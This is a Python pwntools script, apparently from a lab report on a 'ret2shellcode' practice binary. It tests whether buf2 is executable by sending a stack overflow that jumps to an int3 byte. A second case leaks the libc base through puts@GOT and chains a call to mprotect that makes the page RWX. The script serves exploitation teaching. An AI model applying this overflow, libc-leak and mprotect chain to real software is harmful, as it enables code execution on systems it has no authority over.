#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Is buf2 executable?  (report 4.2)

A single int3 opcode (0xCC) is placed at buf2 and the return address points at
buf2.  If the byte is executed the process dies with SIGTRAP (5); if the page
is not executable it dies with SIGSEGV (11) before anything is executed.
Case 1 does what the classroom payload does, case 2 calls mprotect() first.
"""
import sys
import os
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "exploits"))
from common import *

context.log_level = "error"
elf, libc = setup(challenge("02_ret2shellcode/ret2shellcode"), runtime_libc(32))
context.log_level = "error"

PUTS_PLT, GOT_PUTS, MAIN = 0x080483E0, 0x0804A014, 0x0804852D
BUF2, BUF2_PAGE = 0x0804A080, 0x0804A000
PROMPT = b"No system for you this time !!!"
INT3 = b"\xcc"

p = start(elf.path)
p.recvuntil(PROMPT)
p.sendline(INT3.ljust(0x70, b"A") + p32(BUF2))            # jump to buf2 right away
case1 = p.poll(True)
p.kill()

p = start(elf.path)
p.recvuntil(PROMPT)
p.sendline(INT3.ljust(0x70, b"A") + p32(PUTS_PLT) + p32(MAIN) + p32(GOT_PUTS))   # leak libc
p.recvuntil(b"bye bye ~")
libc_base = u32(p.recvn(4)) - libc.sym["puts"]
p.recvuntil(PROMPT)
p.sendline(INT3.ljust(0x68, b"A") + p32(libc_base + libc.sym["mprotect"]) + p32(BUF2)
           + p32(BUF2_PAGE) + p32(0x1000) + p32(7))       # mprotect(page, RWX), then jump
case2 = p.poll(True)

SIGNALS = {-5: "SIGTRAP", -11: "SIGSEGV"}
print("[1] int3 at buf2, classroom payload          : exit status %-4d (%s)" % (case1, SIGNALS.get(case1, "?")))
print("    -> the page of buf2 is %s" % ("executable" if case1 == -5 else "NOT executable"))
print("[2] int3 at buf2 after mprotect(page, RWX)   : exit status %-4d (%s)" % (case2, SIGNALS.get(case2, "?")))
print("    -> the int3 was %s" % ("executed" if case2 == -5 else "not executed"))
